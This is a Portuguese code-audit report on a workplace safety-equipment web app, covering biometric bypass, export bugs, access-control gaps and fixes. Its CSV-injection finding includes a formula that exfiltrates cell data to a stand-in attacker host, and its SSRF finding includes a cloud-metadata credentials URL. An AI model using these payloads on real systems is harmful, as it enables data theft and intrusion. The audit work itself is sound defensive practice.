# Auditoria de código-fonte — rccWebEPI / NewWebEpi

**Repositório:** https://github.com/xcoelho/rccWebEPI
**Commit auditado:** `8b45ae8` — *"feat(ponto-entrega): adiciona biometria/Ponto de Entrega e corrige achados da análise web"*
**Data:** 18/12/2026 · **Veredito:** ❌ **FAIL** — 1 Crítica, 4 Altas, 11 Médias, 7 Baixas

> Resposta curta à pergunta "as funcionalidades estão todas ok?": **não.** Build, testes e a
> maior parte dos fluxos estão sólidos, mas existem **5 defeitos que afetam dados entregues ao
> cliente final** (ficha de EPI em PDF, exportação para auditoria, QR de verificação, isolamento
> entre setores) e **1 falha de segurança crítica** no caminho de produção da biometria facial.

---

## 1. Escopo e método

| Item | Detalhe |
|---|---|
| Escopo | 4 projetos `src/` (37.352 linhas C#, 87 arquivos) + 72 views Razor + 13 scripts `.mjs` + CI + Docker/Compose + 7 scripts shell |
| Método | Build real, execução da suíte de testes, checagens automatizadas de consistência (views↔controllers, redirects), 4 revisões adversatilidade por módulo, e **re-verificação manual linha a linha de cada achado** antes de reportar |
| Ferramentas | .NET SDK 10.0.405, SQL Server 2022 Express (provisionado local), Node 22, Python 3 |

### 1.1 Evidências objetivas (executadas nesta auditoria)

| Verificação | Resultado |
|---|---|
| `dotnet build NewWebEpi.slnx -c Release` | ✅ **0 erros**, 15 avisos (obsolescências QuestPDF/CS86xx — sem impacto funcional) |
| Testes unitários (xUnit) | ✅ **146/146 PASS** |
| Testes de integração (SQL Server 2022 real, RLS ativo) | ✅ **32/32 PASS** — RLS, cross-tenant, concorrência de estoque, PDF |
| `node tests/e2e/pwa-camera-unit.mjs` | ✅ **26/26 PASS** (câmera, service worker, HTTPS) |
| Views Razor × actions de controller (`asp-action`/`Url.Action`) | ✅ **0 referências quebradas** em 72 views / 190 actions |
| `RedirectToAction` / `Redirect("/…")` | ✅ **0 destinos inexistentes** |
| `bash -n` nos 7 scripts de deploy/operação | ✅ **7/7 OK** |
| `dotnet list package --vulnerable --include-transitive` | ✅ **0 pacotes vulneráveis** |
| Deriva migration ↔ modelo | ✅ **nenhuma** (7 tabelas novas íntegras, índices filtrados presentes) |
| Shell scripts / compose | ✅ `bash -n` OK; compose dev/prod coerentes |

**Conclusão de base:** o sistema **compila, os testes passam e o que já foi corrigido continua
corrigido**. Os defeitos abaixo são **lacunas de cobertura**, não regressões do build.

---

## 2. Achados

Legenda de severidade: **C** = Crítica · **A** = Alta · **M** = Média · **B** = Baixa

---

### 🔴 C-1 · CRÍTICA · A barreira de biometria de produção é contornável por configuração — o motor em produção aprova qualquer imagem

**Arquivos:** `deploy/face-engine/main.py:82-101` · `deploy/docker-compose.prod.yml:47-58` · `src/NewWebEpi.Web/Program.cs:193-204` · `src/NewWebEpi.Application/BiometriaContratos.cs:39-42`

**O motor "real" que o compose de produção constrói é um stub que aprova qualquer imagem:**

```python
# deploy/face-engine/main.py:82-101
def verificar(template: str, frames: List[str], threshold: int):
    ...
    liveness = True                                    # nunca recalculado
    score = max(0, threshold - 20) if baixo_score else 96   # 96 para QUALQUER frame
    return {"score": score, "liveness": liveness, "quality": 91}, None
```

O `template` **nunca é comparado** com os frames e o campo `requireLiveness` é declarado no modelo
Pydantic mas **nunca lido**. O próprio arquivo avisa: *"NÃO realiza reconhecimento facial real nem
anti-spoofing"*.

**E o único guarda de Production confia no nome que o próprio stub declara:**

```csharp
// Program.cs:194 — única verificação de "é placeholder?"
if (saude.IndicaPlaceholder)   // Engine/ModelVersion contém "placeholder"?
```

```python
# main.py — /health devolve o nome que o operador configurer
ENGINE = os.environ.get("FACE_ENGINE_NAME", "face-engine-placeholder")
```

**Cenário concreto (caminho de deploy documentado no próprio repositório):**

1. `cp .env.example .env` → `FACE_ENGINE_NAME=face-engine-placeholder`. O compose **exige** essa
   variável (`:?defina FACE_ENGINE_NAME no .env`) e o README manda preencher com o *"motor
   homologado"* → o operador escreve `FACE_ENGINE_NAME=face-engine-v1`, `FACE_ENGINE_MODEL_VERSION=v1.0`.
2. `docker compose -f deploy/docker-compose.prod.yml up -d --build` — o serviço `face-engine` tem
   **tanto `image:` quanto `build: {context: ./face-engine}`**; com `--build` o Compose **constrói o
   stub local** e o executa.
3. `/health` responde `{"status":"ok","engine":"face-engine-v1","modelVersion":"v1.0"}` → sem
   "placeholder" → `IndicaPlaceholder == false` → **o web sobe**.
4. No tablet pareado, o operador aponta a câmera para **uma foto do funcionário, de um estranho ou
   de uma parede em branco** → o motor responde `score 96 / liveness true` → a UI mostra
   *"Identidade confirmada"* → `POST /entrega/{id}/confirmar` registra a retirada **no nome do
   funcionário**. Qualquer pessoa na frente do tablet entrega EPI em nome de qualquer funcionário.

**Por que é bug real:** o README afirma que *"o placeholder em `deploy/face-engine` … derruba o boot
em Production"*. Isso é **falso para o caminho de deploy documentado**: a única checagem é um nome
auto-declarado, e a configuração que o compose exige é justamente a que a neutraliza. O BUG-032 está
marcado como `CORRIGIDO`, mas a correção é apenas nominal.

**Correção sugerida:** (a) trocar a checagem de string por **sonda comportamental** no boot — cadastrar
uma face de teste e exigir que a verificação de outra face **falhe**; (b) remover o `build:` do
`face-engine` no compose de produção e fixar `image:` por digest; (c) fazer o compose recusar
`--build` com o contexto do stub em produção.

---

### 🟠 A-1 · ALTA · Exportações aplicam o filtro de período **depois** do limite de linhas → arquivo silenciosamente vazio ou truncado

**Arquivo:** `src/NewWebEpi.Infrastructure/Services/ExportacaoDadosService.cs` — 7 pontos: `:173`, `:232`, `:297`, `:320`, `:343`, `:383`, `:395`

```csharp
// :232-233 (retiradas)
var dados = await q.OrderByDescending(r => r.DataEntrega).Take(50000).ToListAsync(ct);
return dados.Where(r => NoPeriodo(DataDe(r.DataEntrega), f)).ToList();   // filtro DEPOIS do Take
```

O `WHERE` de data **não vai para o SQL**; o `Take` vai. O relatório na tela faz o oposto
(`EstoqueControllers.cs:433-436` filtra em SQL e conta sem teto) — **tela e exportação divergem**.

**Cenário concreto:** tenant com 60.000 retiradas (5.000 em jan/2026 + 55.000 de mar a dez/2026).
O gestor exporta *"Retiradas, 01/01/2026 a 31/01/2026"*: o SQL traz as 50.000 **mais recentes**
(mar–dez/2026) e o filtro em memória descarta todas.
**Esperado: 5.000 linhas. Atual: 0 linhas — planilha vazia, sem erro, sem aviso de truncamento.**
Em `logs_auditoria` o teto é 10.000 e o log cresce rápido, então o caso é o **cenário normal**, não a exceção.

**Correção sugerida:** empurrar `Inicio`/`Fim` para o SQL (`>= f.Inicio` / `< f.Fim + 1 dia`) **antes**
do `Take`, e sinalizar truncamento no nome/cabeçalho do arquivo.

---

### 🟠 A-2 · ALTA · Devoluções somem de **todas** as fichas de EPI em PDF

**Arquivos:** `src/NewWebEpi.Infrastructure/Services/FichaService.cs:177` · `src/NewWebEpi.Infrastructure/Pdf/FichaPdfGenerator.cs:260-273`

```csharp
// FichaService.cs:177 — o tipo gravado tem CEDILHA
Quando = d.DataHora, Tipo = "Devolução", ...
```
```csharp
// FichaPdfGenerator.cs:265-269
bool Inclui(string tipo) => tipos.Any(t => string.Equals(t, tipo, StringComparison.OrdinalIgnoreCase))
    || (string.Equals(tipo, "Retirada", ...) && tipos.Contains("retiradas"))
    || (string.Equals(tipo, "Devolução", ...) && tipos.Contains("devolucoes"))   // ← exige o PLURAL
```

`"devolucao"` ≠ `"Devolução"` em `OrdinalIgnoreCase` (ç ≠ c), e o fallback exige `"devolucoes"`
(plural, sem acento) — **que nenhum template do sistema produz**. Todos gravam o singular:
`SeedService.cs:418` e `:479`, `FichasControllers.cs:66` (modelo clonado), `AdminController.cs:165`, e
o editor (`wwwroot/js/ficha-editor.js:24`) **só oferece `devolucao`** — ou seja, o usuário não
consegue corrigir pela interface.

**Cenário concreto:** o funcionário retira 3 capacetes (20/11), devolve 1 (05/12) e faz 1 troca (08/12).
A ficha emitida mostra **2 linhas** — a devolução desaparece. A ficha de controle de EPI (NR-6) passa
a documentar **apenas parte do histórico**. O preview no editor **mostra** a devolução (ele usa
`tipo: 'devolucao'`), então o gestor aprova uma prévia que **não corresponde ao PDF entregue**.

**Correção sugerida:** gravar `"Devolucao"` (sem cedilha) em `FichaService.cs:177` **e** normalizar
com Unicode em `Inclui()`; adicionar teste de conteúdo do PDF com 1 devolução.

---

### 🟠 A-3 · ALTA · O QR Code das fichas emitidas **em lote** não contém a URL de verificação

**Arquivos:** `src/NewWebEpi.Infrastructure/Services/ExportacaoDadosService.cs:465` · `src/NewWebEpi.Infrastructure/Services/FichaService.cs:217-225`

```csharp
// ExportacaoDadosService.cs:465 — caminho em LOTE
var gerada = await _fichas.GerarAsync(exp.EmpresaId, fn.Id, f.ModeloId, f.Inicio, f.Fim, exp.UsuarioId, null, true, ct);
//                                                                                            ^^^^ urlBase = null
```
```csharp
// FichaService.cs:217-222 — sem urlBase, o QR recebe só o código
var urlVerificacao = string.IsNullOrWhiteSpace(urlBase) ? null : $"{urlBase.TrimEnd('/')}/fichas/verificar/{codigo}";
using (var qrData = qrGen.CreateQrCode(urlVerificacao ?? codigo, QRCodeGenerator.ECCLevel.Q))
```

O caminho interativo passa o host (`FichasControllers.cs:291` → `..., BaseUrl, ...`); o caminho em
lote passa `null`. Agrava: **`UrlVerificacao` nunca é impresso no PDF** — `FichaPdfGenerator.cs` não
tem nenhuma referência a ele (só o texto `"Código: EPI-…"`).

**Cenário concreto:** o supervisor recebe o ZIP *"Fichas em lote"* (o fluxo principal de emissão em
massa). O funcionário aponta a câmera do celular para o QR → o app procura a string `EPI-9F3C…` → nada
acontece. Não há URL impressa para digitar. **O único caminho de verificação pública fica inutilizável
em 100% das fichas em lote.**

**Correção sugerida:** o job não tem `HttpContext` — usar uma URL base de configuração
(`App:BaseUrl`/`Email:BaseUrl`) no `ExportacaoDadosService.cs:465`, e imprimir `UrlVerificacao` no PDF.

---

### 🟠 A-4 · ALTA · Isolamento por setor não é aplicado nos detalhes de transações → vazamento de dados entre setores

**Arquivo:** `src/NewWebEpi.Web/Controllers/TransacoesControllers.cs:194` (`Retiradas.Detalhes`), `:377` (`Devolucoes.Detalhes`), `:549` (`Trocas.Detalhes`)

Nenhuma das três ações chama `SetorPermitido(...)` / `FuncionarioNoEscopoAsync(...)`:

```csharp
[HttpGet]
public async Task<IActionResult> Detalhes(Guid id, CancellationToken ct)
{
    if (!await PodeVer("retiradas")) return Forbid();
    var r = await Db.Retiradas.AsNoTracking().Include(x => x.Funcionario).ThenInclude(f => f!.Setor) ...
        .FirstOrDefaultAsync(x => x.Id == id && x.EmpresaId == EmpresaId, ct);
    if (r == null) return NotFound();
    ...                                        // ← devolve nome, matrícula, setor, CC, itens
```

Todo o resto do controller **aplica** o filtro: as listas (`:112-116`, `:282-286`, `:445-449`), os
caminhos de escrita (`:179`, `:354`, `:519`), e o resto do sistema (`FuncionariosController.cs:119`,
`FichasControllers.cs:251/288/394`, `BiometriaController.cs:77/92`).

**Cenário concreto:** o nível *"Supervisor de Produção"* (`SeedService.cs:94-104`, `TodosSetores=false`,
só setor Produção, mas `Visualizar=true` em tudo) acessa `/retiradas/detalhes/{id}` de um funcionário
de Manutenção → **HTTP 200** com nome, matrícula, setor, centro de custo, armazém e a tabela de itens
(produto, tamanho, certificado/CA, quantidade, tempo máx., autorização). O mesmo usuário recebe
**403** em `/funcionarios/detalhes/{id}` para o mesmo funcionário. Os IDs saem de
`/api/v1/retiradas` ou da exportação de `logs_auditoria`.

**É uma correção incompleta do BUG-020** — o teste de regressão A3 (`regressao-varredura.mjs:139`)
só exercita `/funcionarios/detalhes/{id}`, por isso a regressão passou despercebida.

**Correção sugerida:** adicionar `if (!SetorPermitido(r.Funcionario?.SetorId)) return Negar();` nas três
ações e **estender o teste A3** para `/retiradas/detalhes/{id}`, `/devolucoes/detalhes/{id}` e
`/trocas/detalhes/{id}`.

---

### 🟡 M-1 · MÉDIA · `/relatorios/agendar` ignora a permissão específica do tipo exportado

**Arquivo:** `src/NewWebEpi.Web/Controllers/RelatoriosController.cs:159-176`

```csharp
if (!await PodeVer("relatorios")) return Negar();
var permitidos = new[] { "retiradas", ..., "funcionarios", "produtos", "estoque", "movimentacoes",
                         "logs_auditoria", "logs_operacionais" };   // ← lista de tipos, não mapa de permissões
```

`ExportacaoDadosService` implementa todos esses tipos, mas cada um tem **entidade de permissão
própria** em `Permissoes.Entidades` (`logs_auditoria`, `funcionarios`, `produtos`, `estoque`,
`movimentacoes`), e os controllers dedicados **exigem** a permissão correspondente
(`LogsAuditoriaController.cs:563/589`, `FuncionariosController`, `ProdutosController`…).

**Cenário concreto:** um nível com **apenas** "Relatórios" (e sem "Logs de Auditoria") agenda
`tipo=logs_auditoria` → o job gera XLSX/CSV com a trilha de auditoria completa do tenant
(Data/Hora, Ação, Entidade, **EntidadeId**, Usuário, E-mail, IP). A UI expõe as 11 opções
incondicionalmente (`Views/Relatorios/Index.cshtml:31-41`).

**Correção sugerida:** mapear `tipo → permissão exigida` e validar com `PodeVer` antes de enfileirar.

---

### 🟡 M-2 · MÉDIA · Permissão **somente leitura** permite emitir fichas e disparar webhook externo

**Arquivo:** `src/NewWebEpi.Web/Controllers/FichasControllers.cs:285` e `:331`

```csharp
if (!await PodeEditar("modelos_ficha") && !await PodeVer("modelos_ficha")) return Negar();
```

A expressão equivale a *"pode se Ver **ou** Editar"*. `PermissionService` expõe `Ver` e `Editar` como
flags independentes e a UI permite marcar "Visualizar" sem "Editar" (`Views/NiveisAcesso/Index.cshtml:115-132`).
Todo o resto do controller usa `!await PodeEditar(...)` (`:43`, `:101`, `:183`, `:202`).

**Cenário concreto:** um nível "Consulta" faz `POST /fichas/emitir` → cria registro `FichasEmitidas`,
grava PDF no storage, **dispara o webhook `ficha.emitida`** para o endpoint externo da empresa e
emite um documento publicamente verificável. `POST /fichas/lote` enfileira um job pesado para a
empresa inteira.

**Correção sugerida:** `if (!await PodeEditar("modelos_ficha")) return Negar();` nas duas ações.

---

### 🟡 M-3 · MÉDIA · Timeout de lock de estoque vira **HTTP 500 genérico** em vez de erro de negócio

**Arquivo:** `src/NewWebEpi.Infrastructure/Services/EstoqueService.cs:20-21` e `:54-55`

```csharp
if (!await AppLock.TentarLockAsync(_db, AppLock.RecursoSaldo(...), ct))
    throw new InvalidOperationException("Não foi possível bloquear o saldo para a baixa. Tente novamente.");
```

O próprio `AjustarAsync` (`EstoqueService.cs:135-139`) converte o **mesmo evento** em
`OperacaoResultado.Falha(...)`. `AppLock.TentarLockAsync` usa `timeoutMs = 10000` e devolve `false`
no erro 51000 (timeout). Em `ExecutarRetiradaAsync` o `catch` genérico apenas relança → o
`ExceptionHandlingMiddleware` devolve a página *"Erro interno" (500)*.

**Cenário concreto:** dois operadores baixam o mesmo saldo (produto X, tam 42, CA-123) e um segura o
lock por >10 s → o segundo vê **"Erro interno"**, sem orientação, e a operação precisa ser refeita
à mão.

**Correção sugerida:** `BaixarAsync`/`EntrarAsync` devem devolver resultado de negócio em timeout,
como `AjustarAsync`.

---

### 🟡 M-4 · MÉDIA · Deadlock entre trocas cruzadas e erro opaco ao usuário

**Arquivo:** `src/NewWebEpi.Infrastructure/Services/TransacaoService.cs:707-745`

Na troca, os locks de saldo são adquiridos **na ordem dos itens**, sem ordenação determinística —
ao contrário do padrão já usado no próprio repositório em `EstoqueService.cs:181`
(`.OrderBy(x => x, StringComparer.Ordinal)`). O caminho da troca também **não** converte
`DbUpdateException`/`DbUpdateConcurrencyException` em erro de negócio (ao contrário de
`TransacaoService.cs:454-477`).

**Cenário concreto:** Operador A troca EPI-A → EPI-B; Operador B, simultaneamente, EPI-B → EPI-A.
T1 segura `saldo(B)` e quer `saldo(A)`; T2 segura `saldo(A)` e quer `saldo(B)` → **ciclo de lock**.
O SQL Server elege uma vítima e aborta a transação → `catch { rollback; throw; }` → **HTTP 500**
genérico, e **a outra troca legítima do par também é abortada**.

**Correção sugerida:** adquirir os locks de saldo da troca em ordem determinística e converter as
exceções de conflito em `OperacaoResultado.Falha`.

---

### 🟡 M-5 · MÉDIA · CSV Injection — campos controlados pelo usuário saem como fórmula executável (CWE-1236)

**Arquivo:** `src/NewWebEpi.Infrastructure/Services/ExportImportEmail.cs:104-110`

```csharp
private static string CsvCampo(string? valor, char sep)
{
    valor ??= "";
    if (valor.Contains(sep) || valor.Contains('"') || valor.Contains('\n') || valor.Contains('\r'))
        return "\"" + valor.Replace("\"", "\"\"") + "\"";
    return valor;      // ← nunca neutraliza '=', '+', '-', '@'
}
```

Aplicado a `Nome`, `Matrícula`, `Observação`, `Motivo`, `Descrição`, `Certificado` — todos
alimentáveis por um administrador de tenant. As aspas **não** protegem contra fórmula: é preciso
prefixar `'`.

**Cenário concreto:** um funcionário chamado `=HYPERLINK("http://atacante/?d="&A1)` é exportado em
CSV → o encarregado abre no Excel → o conteúdo de outras células é exfiltrado.

> **Escopo:** o caminho **XLSX não é afetado** (valores gravados como *shared strings*, sem elementos
> de fórmula). O vetor é exclusivamente o **CSV** (`formato=2`/`3`).

**Correção sugerida:** prefixar `'` quando o campo começa com `=`, `+`, `-` ou `@`.

---

### 🟡 M-6 · MÉDIA · SSRF no webhook — URL aceita sem bloqueio de rede privada

**Arquivos:** `src/NewWebEpi.Web/Controllers/ConfigControllers.cs:724-732` · `src/NewWebEpi.Infrastructure/Services/NotificacaoService.cs:142-149`

Só o esquema é validado (`http`/`https`, máx. 500 chars). Não há bloqueio de `127.0.0.1`,
`169.254.169.254`, `10.0.0.0/8`, `::1` nem allow-list de host. O POST sai da **perímetro interna**
da VPS.

**Cenário concreto:** um administrador de tenant cadastra `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
como webhook → o servidor faz POST para dentro da rede, 3 vezes por evento. Não há leitura direta
da resposta (SSRF cega), mas o POST arbitrário em serviço interno é risco real. A assinatura HMAC
também não inclui timestamp/nonce → sem proteção contra replay.

**Correção sugerida:** resolver o host e recusar faixas privadas/link-local/loopback no cadastro do
webhook; adicionar timestamp/nonce na assinatura.

---

### 🟡 M-7 · MÉDIA · Alerta "Tempo máximo de uso" ignora os "Produtos Monitorados"

**Arquivo:** `src/NewWebEpi.Infrastructure/Services/NotificacaoService.cs:56-60`

O caso irmão (`TipoAlerta.EstoqueBaixo`, `:37-44`) respeita `alerta.Produtos`; o de tempo de uso
ignora o filtro, trazendo **todos** os snapshots da empresa com status ≠ "Em dia".

**Cenário concreto:** alerta "Tempo máximo de uso — EPIs críticos" monitorando **só** a "Luva de
corte" → o e-mail lista capacetes, calçados etc. → o destinatário recebe alertas sobre EPIs que não
monitorou.

**Correção sugerida:** aplicar `alerta.Produtos` no `case TipoAlerta.TempoMaximoUso`.

---

### 🟡 M-8 · MÉDIA · Job diário de manutenção engole falhas de tenant **sem nenhum log**

**Arquivo:** `src/NewWebEpi.Infrastructure/Jobs/Jobs.cs:50-77`

A classe `ManutencaoJobs` **não tem `ILogger`** e o `catch { }` do `:75` não registra nada.

**Cenário concreto:** o SMTP cai às 03:00 → para a empresa X, `RecalcularTempoUsoAsync` ou
`DispararAsync` lança → o `catch` engole → a empresa X **não recebe mais alertas**, o tempo de uso
não é recalculado, e **não existe rastro** em log, no dashboard do Hangfire ou na tabela
`NotificacaoEnvios`. A falha pode passar meses despercebida.

**Correção sugerida:** injetar `ILogger<ManutencaoJobs>` e registrar tenant + exceção.

---

### 🟡 M-9 · MÉDIA · Emissão de fichas em lote: ZIP inteiro em RAM (duplicado) e O(N) consultas sequenciais

**Arquivo:** `src/NewWebEpi.Infrastructure/Services/ExportacaoDadosService.cs:449-496`

`MemoryStream` acumula o ZIP inteiro; `ms.ToArray()` faz uma **cópia integral** antes de gravar;
e cada funcionário dispara ~3 round-trips só para checar se tem movimentações, **mais** ~8 queries e
1 PDF.

**Cenário concreto:** tenant com 5.000 funcionários → ~55.000 round-trips sequenciais + 5.000 PDFs
num único job (Hangfire com `WorkerCount = 2`). Com ~300 KB por ficha ≈ 1,5 GB de ZIP → pico de
~3 GB → `OutOfMemoryException` no worker, ou job que estoura o timeout e é reenfileirado em laço.

**Correção sugerida:** gravar o ZIP em streaming no storage (sem `ms.ToArray()`) e processar os
funcionários em lotes.

---

### 🟡 M-10 · MÉDIA · Versão do termo de consentimento (LGPD) controlada pelo cliente

**Arquivo:** `src/NewWebEpi.Web/Controllers/BiometriaController.cs:80`

```csharp
var versao = string.IsNullOrWhiteSpace(req.ConsentimentoVersao)
    ? RegrasBiometria.VersaoConsentimentoAtual : req.ConsentimentoVersao.Trim();
```

O servidor publica **uma única versão** (`RegrasBiometria.VersaoConsentimentoAtual = "1.0"`), mas
aceita qualquer string vinda do cliente e a grava em `FuncionarioBiometrias.ConsentimentoVersao`.

**Cenário concreto:** `POST /biometria/{id}/capturar` com `{"consentimentoAceito":true,
"consentimentoVersao":"v999"}` → o registro passa a apontar para uma versão de consentimento que
nunca existiu, e a auditoria grava `"consentimento v v999"`. Um cliente adulterado (ou `curl` com
cookie de admin roubado) consegue forjar registros de consentimento.

**Correção sugerida:** fixar `ConsentimentoVersao = RegrasBiometria.VersaoConsentimentoAtual` no
servidor, ignorando o valor do cliente.

---

### 🟡 M-11 · MÉDIA · Os dois guardas de Production leem fontes diferentes de ambiente

**Arquivos:** `src/NewWebEpi.Infrastructure/DependencyInjection.cs:18` · `src/NewWebEpi.Web/Program.cs:178`

```csharp
// DependencyInjection.cs:18 — chave crua de configuração
var ambiente = cfg["ASPNETCORE_ENVIRONMENT"] ?? "";
var ehProducao = string.Equals(ambiente, "Production", StringComparison.OrdinalIgnoreCase);
```
```csharp
// Program.cs:178 — ambiente do host (DOTNET_ENVIRONMENT tem precedência)
if (!migrateFlag && app.Environment.IsProduction()) { ... }
```

Com `DOTNET_ENVIRONMENT=Production` (que o `WebApplication.CreateBuilder` prefere),
`cfg["ASPNETCORE_ENVIRONMENT"]` é **null** → `ehProducao == false` → **o guarda de DI é pulado
inteiro**.

**Escopo honesto:** hoje não é um bypass ativo — `Program.cs:182-186` ainda aborta o boot se
`face.EhStub`. Mas é uma camada de defesa em profundidade **que não protege** em uma configuração
de produção suportada, e que é a única que protege `FaceEngine:BaseUrl` nos runs `--migrate`
(o probe de `/health` é pulado ali, `Program.cs:163-168`).

**Correção sugerida:** usar `IHostEnvironment.EnvironmentName` em `DependencyInjection.cs`.

---

### 🔵 Baixas

| # | Achado | Arquivo |
|---|---|---|
| **B-1** | **API v1: `page` sem teto → overflow de `int` → HTTP 500.** `page = Math.Max(1, page)` sem limite superior; `page=2147483647&pageSize=100` → `(p-1)*ps` = 214.748.364.600 → wrap para `-200` → `Skip(-200)` lança `ArgumentOutOfRangeException` | `ApiV1Controller.cs:60-65` (+ 7 endpoints) |
| **B-2** | **Chave do Data Protection sem proteção e incluída em backup em claro.** As chaves são gravadas no volume `keys-data` sem `ProtectKeysWithCertificate`, e `backup-db-e-arquivos.sh:47-52` empacota storage + key-ring no **mesmo** `tar.gz` sem cifragem (o `rclone crypt` é opcional) → quem lê o backup decifra os templates biométricos de todos os tenants | `Program.cs:42-48` · `deploy/scripts/backup-db-e-arquivos.sh:47-52` |
| **B-3** | **Limite de tentativas faciais é por sessão de entrega.** O contador é escopado em `EntregaId` → após 4 recusas, o operador re-executa `POST /entrega/preparar` e ganha 5 novas tentativas. O freio documentado em `docs/PONTO-ENTREGA-BIOMETRIA.md:18-19` não limita o total de rostos testados no tablet | `PontoEntregaController.cs:260-264` |
| **B-4** | **Desafio facial expirado consome uma tentativa.** TTL de 60 s (`RegrasBiometria.ExpiracaoVerificacaoSegundos`); ao expirar, a verificação vira `Recusada` → conta para o limite de 5 → o operador pode ser bloqueado do reconhecimento facial por lentidão da câmera/iluminação | `PontoEntregaController.cs:271-279` |
| **B-5** | **Fallback consome tentativa com método inválido.** O `ExecuteUpdateAsync` que incrementa `TentativasFallback` roda **antes** de validar o método → erro de digitação ("senha" vs "supervisor") queima uma das 5 tentativas | `PontoEntregaController.cs:467-473` |
| **B-6** | **NRE latente no interceptor de auditoria.** `entry.Property("ExcluidoEmUtc").OriginalValue.Equals(...)` — `OriginalValue` é `object?`; se for `null` (entidade carregada com a coluna nula e depois alterada), o `.Equals` estoura. Hoje **não é alcançável** (nenhum código grava `ExcluidoEmUtc` fora do interceptor) — mas é exatamente o aviso `CS8602` do build | `Interceptors.cs:96` |
| **B-7** | **Sync-over-async no login.** `_users.GetUserAsync(User).Result` bloqueia thread do pool a cada render da tela de login | `AccountController.cs:158` |

---

## 3. O que foi verificado e está **correto**

Não é pouco — o grosso do sistema está sólido:

**Regras de negócio R01–R19** — todas conferidas contra o código, os *CHECK* constraints do banco e
os testes: grupo do funcionário (R01), reposição de EPI vencido (R02), tamanho fixado + autorização
(R03), captura automática de tamanho (R04), limite de 10 bloqueios (R05), baixa atômica com saldo
nunca negativo (R06), elegibilidade de devolução/troca (R07), estoque baixo (R08), tempo de uso
(R09), ficha com snapshot e código único (R10), auditoria (R12), importação com dry-run (R13),
exclusão bloqueada por vínculos (R16), CNPJ/CEP/UF e unicidade (R17), senha de dispositivo (R18),
RLS e imutabilidade (R19), KPIs do dashboard (R15).

**Multi-tenancy** — duplo camadas coerentes e testadas: filtro global de query (tenant + soft delete)
em `AppDbContext.cs:542-569`, `SESSION_CONTEXT('EmpresaId')` reaplicado a cada abertura de conexão
(leitura de pool incluída, `@read_only=0`), RLS com `FILTER` + `BLOCK AFTER INSERT/UPDATE` nas 53
tabas tenant (`SqlSeguranca.cs:8-19`), triggers de imutabilidade em `AuditLogs` e
`MovimentacoesEstoque`, e `AllowAnonymous` restrito a `AccountController`, `AdminController`,
`ApiV1Controller` (chave de API) e `FichasPublicController` — todos com escopo de tenant explícito.
**Nenhum caminho de leitura cross-tenant alcançável foi encontrado.**

**Autorização** — `BaseController` com `[Authorize]`, permissões lidas do banco (não do cookie —
correção do BUG-039 conferida), `AdminRcAuthorize` exigindo host de admin, logout automático quando
o usuário não pertence ao tenant do host, bloqueio por inatividade/2FA/troca de senha no middleware.

**Biometria (caminhos de falha fechada)** — engine fora → `Erro/engine_indisponivel`; template
ilegível → `template_invalido`; sem cadastro → `sem_cadastro`; score/vivacidade abaixo do limiar →
`Recusada`; circuit breaker aberto → falha fechada sem tocar a rede; **`TransacaoService.cs:231-249`
revalida do lado do servidor** o `VerificacaoId` enviado pelo cliente (mesma entrega, mesmo
funcionário, mesmo ponto, aprovada, não reutilizada, não expirada, limiar vigente, biometria ativa,
template não revogado). **Nenhum caminho fail-open foi encontrado no código do web.**

**Outros** — contrato HMAC do webhook correto; cron diário às 03:00 no fuso `America/Sao_Paulo` com
retry; chave de API vinculada ao tenant com revogação/expiração/allow-list de IP; storage rejeita
`..` e paths absolutos; `LocalFileStorageService` com chaves namespaced por `empresaId`; verificação
pública de ficha com código de 64 bits e rate-limit; PWA que só cacheia estáticos e **nunca**
`/entrega`, `/biometria` ou `/api`; nenhum dado biométrico em `localStorage`/`sessionStorage`.

---

## 4. Lacunas de cobertura de teste (por que os defeitos passaram)

| Área | Cobertura atual | Falta |
|---|---|---|
| `ExportacaoDadosService` | **nenhum teste** (nem unitário nem de integração) | filtro, período, `Take`, truncamento, paridade com o relatório → causa **A-1** |
| Conteúdo do PDF da ficha | `FichaPdfGeneratorTests` só verifica o `MediaBox`; o teste de PNG só confere assinatura de bytes | tipos de transação presentes, payload do QR → causa **A-2** e **A-3** |
| `Ver`/`Editar` independentes | nunca testadas no caminho de escrita | causa **M-2** |
| `ManutencaoJobs.ExecutarDiario` | nenhum teste; `IJobScheduler` no-op no fixture | causa **M-8** |
| Isolamento por setor | teste A3 só cobre `/funcionarios/detalhes/{id}` | causa **A-4** |
| Guardas de boot do face-engine | nenhum teste comportamental (inscrever A → verificar B deve falhar) | causa **C-1** |
| Consentimento LGPD | e2e envia sempre o valor correto; integração chama o serviço com a constante | causa **M-10** |
| Limite de tentativas fallback | nenhum teste | causa **B-3/B-5** |
| Timeout de lock / deadlock | nenhum teste | causa **M-3/M-4** |

---

## 5. Prioridade de correção sugerida

| Prioridade | Achados | Ação |
|---|---|---|
| **P0 — antes de qualquer uso em produção** | C-1, A-2, A-3, A-4 | sonda comportamental do motor no boot + fixar imagem do engine por digest; normalizar o tipo da transação; passar a URL base no job de lote; aplicar filtro de setor nos 3 `Detalhes` |
| **P1 — próximo ciclo** | A-1, M-1, M-2, M-10 | mover filtro de período para o SQL; mapa `tipo → permissão`; `PodeEditar` nas escritas de ficha; fixar versão de consentimento no servidor |
| **P2 — endurecimento** | M-3, M-4, M-5, M-6, M-7, M-8, M-9, M-11 | lock com timeout → erro de negócio; ordenação determinística de locks; sanitizar CSV; allow-list de IP no webhook; filtro de produtos no alerta; log no job; streaming do ZIP; unificar a leitura de ambiente |
| **P3 — higiene** | B-1 … B-7 | teto de `page`; cifrar o key-ring no backup; contador de tentativas por funcionário/ponto; TTL do desafio mais generoso; validar método antes de consumir tentativa; `OriginalValue?.Equals`; remover `.Result` |

**Sugestão de processo:** os quatro P0/P1 são exatamente o tipo de defeito que um teste de
regressão automático barraria. Recomendo adicionar, junto com as correções, os testes listados na
seção 4 — foi a ausência deles que deixou 47 bugs anteriores corrigidos porSuccessivamente voltarem
em formas adjacentes.

---

## 6. Limitações desta auditoria

- **Não foi executado o stack completo com Docker** (indisponível no ambiente): os testes E2E
  (`fluxos-http.mjs`, `biometria-admin.mjs`, `entrega-online-biometria.mjs`) e o Playwright com
  câmera falsa **não foram rodados**. O que foi executado: build, 146 unitários, **32 integrais
  com SQL Server 2022 real**, 26 asserções Node de câmera/PWA, além das checagens de consistência
  views↔controllers.
- A auditoria é **estática + testes**; não substitui revisão visual das 72 telas nem teste de
  penetration do ambiente de produção.
- Achados de **Média/Média-baixa** devem ser validados com o contexto do negócio antes de
  priorização — alguns podem ser decisão de projeto (ex.: M-11, B-3, B-4 são questionáveis).
